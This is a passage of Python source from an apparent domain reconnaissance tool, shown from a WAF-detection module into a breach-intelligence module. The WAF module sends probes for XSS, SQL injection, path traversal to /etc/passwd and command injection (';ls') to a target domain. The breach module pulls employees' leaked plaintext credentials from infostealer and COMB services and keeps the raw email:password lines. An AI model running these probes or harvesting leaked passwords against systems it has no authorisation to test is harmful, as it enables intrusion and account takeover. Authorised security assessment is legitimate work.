                            "tls_subject": (svc.get("tls", {}) or {}).get("certificates", {}).get("leaf_data", {}).get("subject_dn", ""),
                        })
                    loc = host.get("location", {})
                    asn = host.get("autonomous_system", {})
                    results["ip_data"][ip] = {
                        "services": services,
                        "ports": [s["port"] for s in services if s.get("port")],
                        "os":       host.get("operating_system", {}).get("product", ""),
                        "country":  loc.get("country", ""),
                        "city":     loc.get("city", ""),
                        "asn":      asn.get("asn", ""),
                        "asn_name": asn.get("name", ""),
                        "labels":   host.get("labels", []),
                        "source":   "censys_legacy_api",
                    }
            except Exception:
                pass

    results["summary"] = {
        "ips_found": len(all_v4),
        "certs_found": len(results["certificates"]),
        "api_used": has_api,
    }
    return results


# ═══════════════════════════════════════════════════════════════
# MODULE: WAFW00F (tool + Python fallback)
# ═══════════════════════════════════════════════════════════════

def scan_wafw00f(domain):
    """
    WAF detection via two methods:
    1. wafw00f binary (if installed): pip install wafw00f
    2. Python fallback: HTTP-based fingerprinting using 40+ WAF
       signatures across headers, cookies, response body, and
       error-page injection probes.
    """
    import subprocess
    import shutil

    wafw00f_bin = shutil.which("wafw00f")

    if wafw00f_bin:
        hdr_file = None
        try:
            cmd = [wafw00f_bin, f"https://{domain}", "-a", "-o", "-"]
            if http_profile(domain):
                import tempfile
                extra = {"User-Agent": profile_user_agent(domain), **profile_headers(domain)}
                with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as fh:
                    fh.write("".join(f"{k}: {v}\n" for k, v in extra.items()))
                    hdr_file = fh.name
                cmd += ["-H", hdr_file]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=45)
            output = result.stdout + result.stderr
            detected = _parse_wafw00f_output(output)
            return {
                "source":         "wafw00f_binary",
                "raw":            output[:3000],
                "detected":       detected,
                "waf_found":      bool(detected),
                "waf_confidence": "high" if detected else "none",
            }
        except subprocess.TimeoutExpired:
            pass
        except Exception:
            pass
        finally:
            if hdr_file:
                try:
                    os.unlink(hdr_file)
                except OSError:
                    pass

    return _wafw00f_python(domain)


def _parse_wafw00f_output(output):
    """Parse wafw00f text output into list of WAF names."""
    detected = []
    for line in output.split("\n"):
        m = re.search(r'is behind (.+?)(?:\s+WAF|\s+\(|\s*$)', line, re.IGNORECASE)
        if m:
            detected.append(m.group(1).strip())
        # Also catch "The site ... is protected by ... firewall"
        m2 = re.search(r'protected by (.+?)(?:\s+firewall|\s*$)', line, re.IGNORECASE)
        if m2 and m2.group(1).strip() not in detected:
            detected.append(m2.group(1).strip())
    return list(set(detected))


def _wafw00f_python(domain):
    """
    Python-based WAF fingerprinter.
    Phase 1: passive — inspect headers/cookies on normal request.
    Phase 2: active  — inject a simple XSS probe and inspect the
             error response (block pages, challenge pages, etc.)
    """
    if not HAS_REQUESTS:
        return {"error": "requests required", "source": "python_fallback"}

    WAF_SIGNATURES = {
        # Format: "WAF Name": {"header": [...], "cookie": [...], "body": [...], "server": [...]}
        "Cloudflare": {
            "header": ["cf-ray", "cf-cache-status", "cf-request-id"],
            "cookie":  ["__cfduid", "cf_clearance", "__cf_bm"],
            "server":  ["cloudflare"],
            "body":    ["Attention Required! | Cloudflare", "Ray ID:", "DDoS protection by Cloudflare"],
        },
        "AWS WAF / Shield": {
            "header": ["x-amzn-requestid", "x-amz-cf-id", "x-amzn-trace-id"],
            "server":  ["awselb", "amazons3"],
            "body":    ["AWS WAF", "Request blocked"],
        },
        "Akamai Kona": {
            "header": ["akamai-ghost-ip", "x-akamai-transformed", "x-check-cacheable"],
            "server":  ["akamaighost", "akamai"],
            "body":    ["Access Denied", "Reference #18.", "AkamaiGHost"],
        },
        "Imperva / Incapsula": {
            "header": ["x-iinfo", "x-cdn"],
            "cookie":  ["incap_ses", "visid_incap"],
            "body":    ["Incapsula incident ID", "/_Incapsula_Resource"],
        },
        "F5 BIG-IP ASM": {
            "header": ["x-waf-event-info", "x-cnection"],
            "cookie":  ["ts", "BIGipServer"],
            "body":    ["The requested URL was rejected", "F5 Networks"],
            "server":  ["BigIP", "BIG-IP"],
        },
        "Sucuri": {
            "header": ["x-sucuri-id", "x-sucuri-cache"],
            "server":  ["Sucuri/Cloudproxy"],
            "body":    ["Access Denied - Sucuri Website Firewall", "sucuri.net"],
        },
        "Barracuda WAF": {
            "cookie":  ["barra_counter_session", "BNI__BARRACUDA_LB_COOKIE"],
            "body":    ["barracuda", "Barracuda Networks"],
        },
        "Fortinet FortiWeb": {
            "header": ["x-protected-by"],
            "cookie":  ["FORTIWAFSID"],
            "body":    ["FortiWeb", "Application Firewall", ".fgd_icon"],
            "server":  ["fortigate"],
        },
        "ModSecurity": {
            "body":    ["ModSecurity", "This error was generated by Mod_Security",
                        "mod_security", "NOYB"],
            "header": ["x-mod-security"],
        },
        "Wordfence": {
            "body":    ["generated by Wordfence", "Wordfence", "wfCBLlookup"],
        },
        "Nginx WAF": {
            "body":    ["nginx", "openresty"],
            "server":  ["nginx", "openresty"],
        },
        "Wallarm": {
            "header": ["x-wallarm-node"],
            "body":    ["Wallarm", "wallarm"],
        },
        "Radware AppWall": {
            "body":    ["Unauthorized Activity Has Been Detected", "Radware"],
            "cookie":  ["RDWR"],
        },
        "DenyALL WAF": {
            "cookie":  ["sessioncookie"],
            "body":    ["DenyALL", "Denied by Deny All"],
        },
        "Reblaze": {
            "cookie":  ["rbzid"],
            "header": ["x-reblaze-protection"],
            "body":    ["reblaze"],
        },
        "StackPath": {
            "header": ["x-sp-url", "x-sp-waf"],
            "body":    ["StackPath", "stackpath"],
        },
        "Varnish": {
            "header": ["x-varnish", "via"],
            "body":    ["varnish cache server"],
            "server":  ["varnish"],
        },
        "Fastly": {
            "header": ["x-fastly-request-id", "fastly-restarts"],
            "server":  ["fastly"],
        },
        "Vercel Edge": {
            "header": ["x-vercel-id", "x-vercel-cache"],
            "server":  ["vercel"],
        },
        "Pantheon": {
            "header": ["x-pantheon-styx-hostname"],
            "cookie":  ["STYXKEY"],
        },
        "Squarespace": {
            "header": ["x-sqsp-version"],
        },
        "Netlify": {
            "header": ["x-nf-request-id"],
            "server":  ["netlify"],
        },
        "Azure Front Door": {
            "header": ["x-azure-ref", "x-fd-healthprobe"],
            "server":  ["Microsoft-Azure-Application-Gateway"],
        },
        "Google Cloud Armor": {
            "header": ["x-cloud-trace-context", "x-goog-backend"],
            "server": ["gfe", "google frontend", "gws"],
            "body":   ["google cloud armor", "request blocked by cloud armor"],
        },
        "Edgio / Limelight": {
            "header": ["x-hw", "x-ec-custom-error"],
        },
        "DataDome": {
            "cookie":  ["datadome"],
            "body":    ["datadome", "DataDome"],
        },
        "Kasada": {
            "header": ["x-kpsdk-ct"],
            "body":    ["kasada"],
        },
        "PerimeterX": {
            "header": ["x-px-logid"],
            "cookie":  ["_px", "_pxhd", "_pxvid"],
            "body":    ["PerimeterX", "px-captcha"],
        },
        "hCaptcha / Bot Protection": {
            "body":    ["hcaptcha.com", "h-captcha"],
        },
        "Kona (Akamai Bot Manager)": {
            "cookie":  ["ak_bmsc", "_abck"],
            "header": ["x-akamai-edgescape"],
        },
    }

    # Phase 1: Normal GET request
    normal_resp = None
    for scheme in ["https", "http"]:
        try:
            normal_resp = requests.get(
                f"{scheme}://{domain}", timeout=10, allow_redirects=True,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
                                       "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
                verify=False,
            )
            break
        except Exception:
            continue

    # Phase 2: Probe request with a benign XSS-like payload
    probe_resp = None
    PROBE_PATHS = [
        "/?q=<script>alert(1)</script>",
        "/?id=1%27%20OR%20%271%27=%271",
        "/?file=../../../etc/passwd",
        "/?cmd=;ls",
    ]
    for path in PROBE_PATHS:
        try:
            probe_resp = requests.get(
                f"https://{domain}{path}", timeout=8, allow_redirects=True,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"},
                verify=False,
            )
            break
        except Exception:
            continue

    detections = {}

    def check_response(resp, phase):
        if not resp:
            return
        hdrs = {k.lower(): v.lower() for k, v in resp.headers.items()}
        body = (resp.text or "")[:10000].lower()
        cookies = {c.name.lower(): c.value.lower() for c in resp.cookies}
        server = hdrs.get("server", "")

        for waf, sigs in WAF_SIGNATURES.items():
            score = 0
            matched = []
            for h in sigs.get("header", []):
                if h.lower() in hdrs:
                    score += 2
                    matched.append(f"header:{h}")
            for c in sigs.get("cookie", []):
                if any(c.lower() in ck for ck in cookies):
                    score += 3
                    matched.append(f"cookie:{c}")
            for b in sigs.get("body", []):
                if b.lower() in body:
                    score += 2
                    matched.append(f"body:{b[:30]}")
            for s in sigs.get("server", []):
                if s.lower() in server:
                    score += 3
                    matched.append(f"server:{s}")
            if score > 0:
                if waf not in detections:
                    detections[waf] = {"score": 0, "evidence": [], "phases": []}
                detections[waf]["score"] += score
                detections[waf]["evidence"].extend(matched)
                if phase not in detections[waf]["phases"]:
                    detections[waf]["phases"].append(phase)

    check_response(normal_resp, "passive")
    check_response(probe_resp, "probe")

    # Check if probe got blocked (status 403/406/429/503)
    probe_blocked = False
    probe_status = None
    if probe_resp:
        probe_status = probe_resp.status_code
        if probe_resp.status_code in (403, 406, 429, 503):
            probe_blocked = True

    # Build sorted result list
    detected_list = []
    for waf, info_d in sorted(detections.items(), key=lambda x: -x[1]["score"]):
        detected_list.append({
            "waf": waf,
            "confidence": "high" if info_d["score"] >= 5 else "medium" if info_d["score"] >= 3 else "low",
            "score": info_d["score"],
            "evidence": list(set(info_d["evidence"]))[:6],
            "phases": info_d["phases"],
        })

    # Deduplicate overlapping WAFs (e.g. Cloudflare + Cloudflare WAF from tech module)
    seen_wafs = set()
    unique_detected = []
    for d_item in detected_list:
        key = d_item["waf"].split()[0].lower()
        if key not in seen_wafs:
            seen_wafs.add(key)
            unique_detected.append(d_item)

    high_conf = [w for w in unique_detected if w["confidence"] in ("high", "medium")]

    return {
        "source":         "python_fallback",
        "waf_found":      bool(high_conf or unique_detected),
        "waf_confidence": "none" if not unique_detected else ("high" if high_conf else "low"),
        "detected":       unique_detected,
        "high_confidence": high_conf,
        "probe_blocked":  probe_blocked,
        "probe_status":   probe_status,
        "normal_status":  normal_resp.status_code if normal_resp else None,
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: BREACH INTELLIGENCE (leaks, infostealer, credentials)
# ═══════════════════════════════════════════════════════════════

def scan_breachintel(domain):
    """
    Aggregates breach & credential leak intelligence from 4 free sources:

    Source 1 — Hudson Rock Cavalier (FREE, no key)
        Infostealer database: stolen credentials, victim machine metadata,
        compromised dates, victim IPs, computer names, anti-virus status.
        Endpoints:
          /search-by-domain   → corporate infostealer hits
          /urls-by-domain     → stolen URL/credential pairs

    Source 2 — Chiasmodon API (FREE tier, no key required)
        Credential leak search:
          /CompanyEmployeLogins  → employee username+password combos
          /CompanyClientLogins   → customer credential leaks
          /CompanyEmails         → email enumeration
          /CompanyRelated        → related domains

    Source 3 — HaveIBeenPwned public breach list (FREE, no key)
        Checks domain against all known public breaches.
        Returns breach names, dates, data classes exposed.

        Domain-based breach lookup with source names.

    Optional (if env vars set):
        HIBP_API_KEY           → per-email breach lookup
        CHIASMODON_API_KEY     → full Chiasmodon results
    """
    import os

    hibp_key        = os.environ.get("HIBP_API_KEY", "").strip()
    chiasmodon_key  = os.environ.get("CHIASMODON_API_KEY", "").strip()

    results = {
        "domain": domain,
        "sources": {},
        "summary": {
            "total_employees_leaked": 0,
            "total_clients_leaked": 0,
            "total_emails_found": 0,
            "total_infostealer_hits": 0,
            "breach_names": [],
            "critical_findings": [],
        },
        "api_keys_used": {
            "hibp": bool(hibp_key),
                "chiasmodon": bool(chiasmodon_key),
        }
    }

    d = quote(domain)

    # ══════════════════════════════════════════════════════
    # SOURCE 1: HUDSON ROCK CAVALIER — FREE, NO KEY
    # ══════════════════════════════════════════════════════
    hr = {
        "status": "ok", "employees": [], "clients": [], "urls": [],
        "total_employees": 0, "total_clients": 0,
        "email_stealer_checks": [],  # per-email stealer lookup results
    }

    HR_HEADERS = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "application/json",
        "Content-Type": "application/json",
    }

    def hr_get(url):
        """Robust Hudson Rock fetch — handles SSL, redirects, any 2xx."""
        try:
            r = requests.get(
                url, timeout=20, allow_redirects=True,
                headers=HR_HEADERS, verify=False,
            )
            if r.status_code in (200, 201, 202):
                return r.json()
            # Also try parsing non-200 that still has JSON (HR sometimes returns 202)
            try:
                j = r.json()
                if isinstance(j, dict) and ("employees" in j or "stealers" in j or "message" in j):
                    return j
            except Exception:
                pass
        except Exception as ex:
            hr["status"] = f"error: {str(ex)[:80]}"
        return None

    # Domain infostealer search
    # Actual API response shape (verified):
    # { "total": 15, "employees": 11, "users": 4, "third_parties": 23,
    #   "data": {"employees_urls": [...], "clients_urls": [...]},
    #   "stats": {"totalEmployees": 5, "totalUsers": 2, ...},
    #   "antiviruses": {"list": [...]},
    #   "stealerFamilies": {"RedLine": 10, "Lumma": 2, ...},
    #   "employeePasswords": {"totalPass":19, "too_weak":{}, "weak":{}, "strong":{}},
    #   "thirdPartyDomains": [{"domain":"...", "occurrence":N}],
    #   "last_employee_compromised": "2024-09-02T...",
    # }
    try:
        data = hr_get(
            f"https://cavalier.hudsonrock.com/api/json/v2/osint-tools/search-by-domain?domain={d}"
        )
        if data and isinstance(data, dict):
            # Top-level counts (all integers in real response)
            hr["total_employees"]  = data.get("employees", 0) or 0
            hr["total_clients"]    = data.get("users", 0) or 0
            hr["total_records"]    = data.get("total", 0) or 0
            hr["total_stealers_db"]= data.get("totalStealers", 0) or 0
            hr["third_parties"]    = data.get("third_parties", 0) or 0

            # Timestamps
            hr["last_employee_compromised"] = (data.get("last_employee_compromised") or "")[:10]
            hr["last_user_compromised"]     = (data.get("last_user_compromised") or "")[:10]

            # Stealer families breakdown
            sf = data.get("stealerFamilies", {}) or {}
            hr["stealer_families"] = {k: v for k, v in sf.items() if k != "total"}
            hr["stealer_families_total"] = sf.get("total", 0)

            # Antivirus stats
            av = data.get("antiviruses", {}) or {}
            hr["antiviruses"] = {
                "total":     av.get("total", 0),
                "found_pct": av.get("found", 0),
                "free_pct":  av.get("free", 0),
                "list":      av.get("list", []) or [],
            }

            # Password strength
            ep = data.get("employeePasswords", {}) or {}
            hr["employee_passwords"] = {
                "total":    ep.get("totalPass", 0),
                "too_weak": (ep.get("too_weak") or {}).get("qty", 0),
                "weak":     (ep.get("weak") or {}).get("qty", 0),
                "medium":   (ep.get("medium") or {}).get("qty", 0),
                "strong":   (ep.get("strong") or {}).get("qty", 0),
            }

            # Stolen URLs grouped by employee/client
            d_inner = data.get("data", {}) or {}
            hr["employee_urls"] = d_inner.get("employees_urls", []) or []
            hr["client_urls"]   = d_inner.get("clients_urls", []) or []
            hr["all_urls"]      = d_inner.get("all_urls", []) or []

            # Stats (deduplicated unique victims)
            stats = data.get("stats", {}) or {}
            hr["unique_employees"] = stats.get("totalEmployees", 0)
            hr["unique_clients"]   = stats.get("totalUsers", 0)

            # Third-party domains these victims also had credentials for
            hr["third_party_domains"] = (data.get("thirdPartyDomains") or [])[:20]

            results["summary"]["total_infostealer_hits"] += hr["total_employees"] + hr["total_clients"]

            # Critical findings
            if hr["total_employees"] > 0:
                results["summary"]["critical_findings"].append({
                    "source": "hudsonrock",
                    "type":   "employees_infected_infostealer",
                    "detail": f"{hr['total_employees']} employee machines infected — last: {hr['last_employee_compromised']}",
                })
            if hr["stealer_families"]:
                top_family = max(hr["stealer_families"].items(), key=lambda x: x[1] if isinstance(x[1], int) else 0)
                results["summary"]["critical_findings"].append({
                    "source": "hudsonrock",
                    "type":   "stealer_family_identified",
                    "detail": f"Primary malware: {top_family[0]} ({top_family[1]} infections)",
                })

            # NOTE: this block used to build `employee_emails` from
            # hr["employee_urls"], but its loop body was a bare `pass`, so the
            # set was always empty, the `if employee_emails:` below never fired
            # and hr["email_stealer_checks"] was always []. The per-email check
            # that actually runs is SOURCE 5 further down, which now reads every
            # harvested address. Kept here only as the per-email result shape.
            employee_emails = set()

            def check_email_stealer(email):
                try:
                    from urllib.parse import quote as _quote
                    d_email = hr_get(
                        f"https://cavalier.hudsonrock.com/api/json/v2/osint-tools/search-by-email?email={_quote(email)}"
                    )
                    # Actual response: {"message":"...", "stealers":[{...}],
                    #   "total_corporate_services":5, "total_user_services":200}
                    if d_email and isinstance(d_email, dict):
                        stealers = d_email.get("stealers", []) or []
                        if stealers:
                            return {
                                "email":                    email,
                                "compromised":              True,
                                "total_corporate_services": d_email.get("total_corporate_services", 0),
                                "total_user_services":      d_email.get("total_user_services", 0),
                                "stealers": [{
                                    "date_compromised":  (s.get("date_compromised") or "")[:10],
                                    "computer_name":     s.get("computer_name", ""),
                                    "operating_system":  s.get("operating_system", ""),
                                    "malware_path":      s.get("malware_path", ""),
                                    "ip":                s.get("ip", ""),
                                    "antiviruses":       s.get("antiviruses", []) or [],
                                    "total_corporate":   s.get("total_corporate_services", 0),
                                    "total_personal":    s.get("total_user_services", 0),
                                    "top_passwords":     (s.get("top_passwords") or [])[:5],
                                    "top_logins":        (s.get("top_logins") or [])[:5],
                                } for s in stealers[:5]],
                            }
                        else:
                            return {"email": email, "compromised": False}
                except Exception:
                    pass
                return None

            if employee_emails:
                with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
                    email_results = list(ex.map(check_email_stealer, list(employee_emails)[:10]))
                hr["email_stealer_checks"] = [r for r in email_results if r is not None]
                for ec in hr["email_stealer_checks"]:
                    if ec.get("compromised"):
                        results["summary"]["critical_findings"].append({
                            "source": "hudsonrock_email",
                            "type":   "email_infostealer_confirmed",
                            "detail": f"{ec['email']} — {ec['total_corporate_services']} corp + {ec['total_user_services']} personal services stolen",
                        })
        else:
            hr["status"] = "no_data"
    except Exception as ex:
        hr["status"] = f"error: {ex}"

    results["sources"]["hudsonrock"] = hr

    # ══════════════════════════════════════════════════════
    # SOURCE 2: CHIASMODON API — FREE TIER, NO KEY NEEDED
    # ══════════════════════════════════════════════════════
    chia = {"status": "ok", "employee_logins": [], "client_logins": [], "emails": [], "related": []}
    CHIA_BASE = "http://chiasmodon.online/v2"
    CHIA_KEY  = chiasmodon_key  # empty string = free tier

    def chia_get(endpoint, page=1):
        url = f"{CHIA_BASE}/{endpoint}?q={d}&key={CHIA_KEY}&page={page}"
        try:
            r = requests.get(
                url, timeout=20, allow_redirects=True,
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
                    "Accept": "application/json, text/plain, */*",
                },
                verify=False,
            )
            if r.status_code in (200, 201, 202):
                try:
                    return r.json()
                except Exception:
                    return None
        except Exception:
            pass
        return None

    def chia_parse(raw):
        """
        Parse Chiasmodon response — actual format is a LIST:
        [{"data": [{entry}, {entry}...], "page": 1}]
        Each entry has: username, email, password, country, date
        """
        if not raw:
            return []
        # Unwrap list wrapper
        if isinstance(raw, list):
            entries = []
            for item in raw:
                if isinstance(item, dict):
                    entries.extend(item.get("data", []) or [])
                elif isinstance(item, list):
                    entries.extend(item)
            return entries
        # Direct dict
        if isinstance(raw, dict):
            if raw.get("error"):
                return []
            return raw.get("data", []) or []
        return []

    # Employee logins — fetch pages 1 and 2
    try:
        raw1 = chia_get("CompanyEmployeLogins", page=1)
        raw2 = chia_get("CompanyEmployeLogins", page=2)
        logins = chia_parse(raw1) + chia_parse(raw2)
        chia["employee_logins"] = [l for l in logins if isinstance(l, dict)][:200]
        results["summary"]["total_employees_leaked"] += len(chia["employee_logins"])
        for login in chia["employee_logins"][:20]:
            pw   = login.get("password", "") or ""
            user = login.get("email", "") or login.get("username", "") or login.get("user", "") or ""
            if pw and len(pw) > 2:
                results["summary"]["critical_findings"].append({
                    "source": "chiasmodon",
                    "type":   "employee_plaintext_password",
                    "detail": f"{user} — pass: {pw[:3]}{'*'*max(0,len(pw)-3)} ({login.get('date','')})",
                })
    except Exception as ex:
        chia["employee_status"] = f"error: {ex}"

    # Client logins — fetch pages 1 and 2
    try:
        raw1 = chia_get("CompanyClientLogins", page=1)
        raw2 = chia_get("CompanyClientLogins", page=2)
        logins = chia_parse(raw1) + chia_parse(raw2)
        chia["client_logins"] = [l for l in logins if isinstance(l, dict)][:200]
        results["summary"]["total_clients_leaked"] += len(chia["client_logins"])
    except Exception as ex:
        chia["client_status"] = f"error: {ex}"

    # Company emails
    try:
        raw = chia_get("CompanyEmails")
        emails = chia_parse(raw)
        chia["emails"] = [e for e in emails if isinstance(e, (dict, str))][:200]
        results["summary"]["total_emails_found"] += len(chia["emails"])
    except Exception:
        pass

    # Related domains
    try:
        raw = chia_get("CompanyRelated")
        related = chia_parse(raw)
        chia["related"] = [r for r in related if isinstance(r, (dict, str))][:30]
    except Exception:
        pass

    results["sources"]["chiasmodon"] = chia

    # ══════════════════════════════════════════════════════
    # SOURCE 3: HAVEIBEENPWNED — PUBLIC BREACH LIST (FREE)
    # ══════════════════════════════════════════════════════
    hibp = {"status": "ok", "breaches": [], "domain_breaches": []}

    # Get full public breach list and filter by domain
    try:
        r = req("https://haveibeenpwned.com/api/v3/breaches", timeout=20,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
        if r:
            all_breaches = r.json()
            # Match breaches where this domain appears as the breach domain
            dom_lo = domain.lower(); base_lo = dom_lo.split(".")[0]
            matched = [b for b in all_breaches if
                       (dom_lo in (b.get("Domain","") or "").lower()
                        or ((b.get("Domain","") or "").lower() and (b.get("Domain","") or "").lower() in dom_lo))
                       or (len(base_lo)>=5 and base_lo==(b.get("Name","") or "").lower())]
            hibp["domain_breaches"] = [{
                "name":         b.get("Name", ""),
                "title":        b.get("Title", ""),
                "domain":       b.get("Domain", ""),
                "breach_date":  b.get("BreachDate", ""),
                "added_date":   b.get("AddedDate", "")[:10],
                "pwn_count":    b.get("PwnCount", 0),
                "data_classes": b.get("DataClasses", []),
                "description":  re.sub(r'<[^>]+>', '', b.get("Description", ""))[:200],
                "verified":     b.get("IsVerified", False),
            } for b in matched]
            hibp["total_known_breaches"] = len(all_breaches)
            for b in hibp["domain_breaches"]:
                bname = b["title"] or b["name"]
                if bname not in results["summary"]["breach_names"]:
                    results["summary"]["breach_names"].append(bname)
    except Exception as ex:
        hibp["status"] = f"error: {ex}"

    # Per-email lookup (requires HIBP_API_KEY)
    if hibp_key:
        emails_to_check = []
        # Collect emails from chiasmodon results
        for e_item in chia.get("emails", [])[:10]:
            email = e_item if isinstance(e_item, str) else e_item.get("email", "")
            if email and "@" in email:
                emails_to_check.append(email)
        for login in chia.get("employee_logins", [])[:5]:
            email = login.get("email", "")
            if email and "@" in email:
                emails_to_check.append(email)

        email_results = {}
        for email in list(set(emails_to_check))[:10]:
            try:
                r = req(
                    f"https://haveibeenpwned.com/api/v3/breachedaccount/{quote(email)}",
                    timeout=10,
                    headers={"hibp-api-key": hibp_key, "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
                )
                if r:
                    email_results[email] = [b.get("Name") for b in r.json()]
                import time; time.sleep(1.5)  # HIBP rate limit
            except Exception:
                pass
        if email_results:
            hibp["per_email_breaches"] = email_results

    results["sources"]["hibp"] = hibp

    # ══════════════════════════════════════════════════════

    # ══════════════════════════════════════════════════════
    # SOURCE 4: PROXYNOVA COMB — FREE, NO KEY, 3.2B RECORDS
    # ══════════════════════════════════════════════════════
    #
    # COMB = Combination Of Many Breaches (Feb 2021 leak)
    # 3.2 billion credentials from Netflix, LinkedIn, etc.
    # API: GET https://api.proxynova.com/comb?query=@domain.com
    #      &start=0&limit=100
    # Rate limit: ~100 req/min. Max 100 results per page.
    # We query @domain to get all leaked emails for the domain,
    # then paginate up to 5 pages (500 results max per scan).
    # ══════════════════════════════════════════════════════
    pn = {
        "status": "ok",
        "total_count": 0,
        "lines": [],           # raw "email:password" strings
        "parsed": [],          # [{email, password, redacted}]
        "unique_emails": [],
        "sample_passwords": [], # unique passwords, partially redacted
    }

    try:
        COMB_URL   = "https://api.proxynova.com/comb"
        COMB_QUERY = f"@{domain}"   # search all emails @domain
        COMB_LIMIT = 100
        MAX_PAGES  = 5              # 500 results max to avoid hammering

        all_lines = []
        total_count = 0

        for page in range(MAX_PAGES):
            r = req(
                f"{COMB_URL}?query={quote(COMB_QUERY)}&start={page*COMB_LIMIT}&limit={COMB_LIMIT}",
                timeout=15,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
            )
            if not r:
                if page == 0:
                    pn["status"] = "unreachable"
                break

            data = r.json()
            if page == 0:
                total_count = data.get("count", 0)
                pn["total_count"] = total_count

            batch = data.get("lines", [])
            if not batch:
                break
            all_lines.extend(batch)

            # Stop early if we got all results
            if len(all_lines) >= total_count:
                break

            # Small delay to respect ~100 req/min
            import time as _time
            _time.sleep(0.7)

        pn["lines"] = all_lines

        # Parse "email:password" pairs
        seen_emails = set()
        seen_passwords = set()
        parsed = []

        for line in all_lines:
            if ":" not in line:
                continue
            # Split on first colon only — passwords can contain colons
            colon_idx = line.index(":")
            email_part = line[:colon_idx].strip().lower()
            pw_part    = line[colon_idx + 1:].strip()

            # Strict: only accept emails whose domain exactly matches target
            if "@" not in email_part or "." not in email_part:
                continue
            if email_part.split("@")[-1] != domain.lower():
                continue

            seen_emails.add(email_part)

            # Partially redact password for display: show first 3 chars
            pw_display = pw_part[:3] + "●" * max(0, len(pw_part) - 3) if pw_part else ""

            parsed.append({
                "email":    email_part,
                "password": pw_display,
                "pw_len":   len(pw_part),
                "has_password": bool(pw_part),
            })

            # Collect unique password patterns (for risk analysis)
            if pw_part and pw_part not in seen_passwords and len(seen_passwords) < 20:
                seen_passwords.add(pw_part)

        pn["parsed"]          = parsed
        pn["unique_emails"]   = sorted(seen_emails)
        pn["unique_count"]    = len(seen_emails)

        # Build sample password list (partially redacted)
        pn["sample_passwords"] = [
            p[:3] + "●" * max(0, len(p) - 3)
            for p in list(seen_passwords)[:15]
        ]

        # Password strength analysis
        weak_patterns = [
            r'^\d{4,8}$',                    # pure numeric short
            r'^(password|pass|123|abc)',       # common prefixes
            r'^(.)\1{3,}$',                   # repeated chars
            r'^[a-z]{4,8}$',                  # pure lowercase short
        ]
        weak_count = 0
        for p in seen_passwords:
            if any(re.search(pat, p, re.IGNORECASE) for pat in weak_patterns):
                weak_count += 1
        pn["weak_password_count"] = weak_count

        # Push critical findings for plaintext passwords of domain emails
        if pn["unique_count"] > 0:
            results["summary"]["total_employees_leaked"] += pn["unique_count"]
            results["summary"]["critical_findings"].append({
                "source": "proxynova_comb",
                "type": "comb_credentials_found",
                "detail": (
                    f"{pn['unique_count']} unique emails with plaintext passwords "
                    f"in COMB dataset ({pn['total_count']} total records)"
                ),
            })

    except Exception as ex:
        pn["status"] = f"error: {str(ex)}"

    results["sources"]["proxynova_comb"] = pn

    # ══════════════════════════════════════════════════════
    # SOURCE 5: HUDSON ROCK PER-EMAIL STEALER CHECK
    # Collects all emails from: chiasmodon + proxynova
    # and checks each against Hudson Rock Cavalier (free).
    # ══════════════════════════════════════════════════════
    all_stealer_emails = set()
    _dom_lo = domain.lower()

    # EMPLOYEES ONLY. Every address below is filtered through
    # _is_company_email, which admits only addresses at the company's own
    # domains (the target plus its organisational domain). Client addresses —
    # the target's customers, at gmail.com or their own employer's domain —
    # are never looked up: they are other people, out of scope for a domain
    # assessment, and querying them would be its own privacy problem.
    # chia["client_logins"] is deliberately not read here.
    _company_doms = _company_domains(domain)

    # Chiasmodon employee logins
    for _login in chia.get("employee_logins", []):
        _em = (_login.get("email") or _login.get("username") or "").lower().strip()
        if _is_company_email(_em, _company_doms):
            all_stealer_emails.add(_em)

    # Chiasmodon email list
    for _e in chia.get("emails", []):
        _em = (_e if isinstance(_e, str) else (_e.get("email") or _e.get("value") or "")).lower().strip()
        if _is_company_email(_em, _company_doms):
            all_stealer_emails.add(_em)

    # ProxyNova — already narrowed by the COMB query, re-checked anyway
    for _em in pn.get("unique_emails", []):
        _em = str(_em).lower().strip()
        if _is_company_email(_em, _company_doms):
            all_stealer_emails.add(_em)

    # Every address the email harvester found. This is the main source: the
    # harvester scrapes the site, crt.sh and DNS, and used to be ignored here
    # (harvested_emails was hardcoded to [] with a comment saying another module
    # would fill it, which nothing ever did). So the stealer check only ever saw
    # credential-leak emails and missed the company's actual published staff
    # addresses — the ones most worth checking.
    try:
        _harvested, _hdetails, _hsources = _collect_domain_emails(domain)
    except Exception:
        _harvested, _hdetails, _hsources = set(), {}, []
    for _em in _harvested:
        _em = (_em or "").lower().strip()
        if _is_company_email(_em, _company_doms):
            all_stealer_emails.add(_em)
    results["sources"]["harvested_emails"] = sorted(
        e for e in _harvested if _is_company_email(e, _company_doms))

    # Final safety guard — one last pass so nothing that is not the company's
    # own address can reach the lookup, whatever a source returned.
    all_stealer_emails = {e for e in all_stealer_emails
                          if _is_company_email(e, _company_doms)}
    results["sources"]["company_domains"] = _company_doms

    # Run the Hudson Rock check on every collected address, in parallel
    hr_per_email = {}
    _skipped = 0
    if all_stealer_emails:
